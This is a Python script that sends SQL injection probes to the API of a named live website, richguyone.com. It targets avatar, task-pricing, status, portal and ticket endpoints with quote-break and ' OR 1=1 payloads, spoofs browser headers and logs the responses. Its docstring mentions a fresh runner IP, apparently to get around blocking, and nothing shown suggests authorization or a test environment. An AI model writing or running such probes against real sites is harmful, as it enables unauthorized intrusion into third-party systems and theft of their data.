#!/usr/bin/env python3
"""Round 3: richguyone.com portal API SQLi probes (fresh runner IP)."""
import json, time, urllib.request, urllib.error, datetime, urllib.parse

OUT = "sqli245619_out3.txt"
L = []

def log(*a):
    s = " ".join(str(x) for x in a)
    L.append(s); print(s, flush=True)
    try:
        open(OUT, "w").write("\n".join(L) + "\n")
    except Exception:
        pass

UA = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Safari/537.36"

def call(method, url, body=None, timeout=25):
    data = json.dumps(body).encode() if body is not None else None
    h = {"User-Agent": UA, "Accept": "application/json, text/plain, */*", "Origin": "https://richguyone.com", "Referer": "https://richguyone.com/"}
    if data:
        h["Content-Type"] = "application/json"
    req = urllib.request.Request(url, data=data, headers=h, method=method)
    t0 = time.time()
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read().decode("utf-8", "replace"), time.time() - t0
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace"), time.time() - t0
    except Exception as ex:
        return -1, repr(ex), time.time() - t0

def main():
    log("SQLI3 START", datetime.datetime.utcnow().strftime("%Y-%m-%d %H:%M:%S"))
    B = "https://richguyone.com"
    tests = [
        ("announce", "GET", "/api/announcement", None),
        ("avatar_base", "GET", "/api/avatar?u=admin", None),
        ("avatar_q", "GET", "/api/avatar?u=admin%27", None),
        ("avatar_or", "GET", "/api/avatar?u=" + urllib.parse.quote("admin' OR '1'='1' -- "), None),
        ("avatar_num", "GET", "/api/avatar?u=1", None),
        ("taskprice_base", "GET", "/api/task-pricing?taskId=1", None),
        ("taskprice_q", "GET", "/api/task-pricing?taskId=1%27", None),
        ("taskprice_or", "GET", "/api/task-pricing?taskId=" + urllib.parse.quote("1 OR 1=1"), None),
        ("kv_base", "GET", "/api/kvtgemeni/google/status?taskId=1", None),
        ("kv_q", "GET", "/api/kvtgemeni/google/status?taskId=1%27", None),
        ("portal", "GET", "/api/portal", None),
        ("ticket_lookup", "POST", "/api/tickets/public", {"action": "lookup", "ticketNo": "1", "accessKey": "1"}),
        ("ticket_lookup_q", "POST", "/api/tickets/public", {"action": "lookup", "ticketNo": "1'", "accessKey": "1"}),
    ]
    for name, m, p, b in tests:
        st, body, dt = call(m, B + p, b)
        log(f"[{name}] {m} {p} -> {st} ({dt:.2f}s) {body[:260]!r}")
        time.sleep(1.2)
    log("SQLI3 DONE", datetime.datetime.utcnow().strftime("%Y-%m-%d %H:%M:%S"))

if __name__ == "__main__":
    try:
        main()
    except Exception as ex:
        log("FATAL", repr(ex))
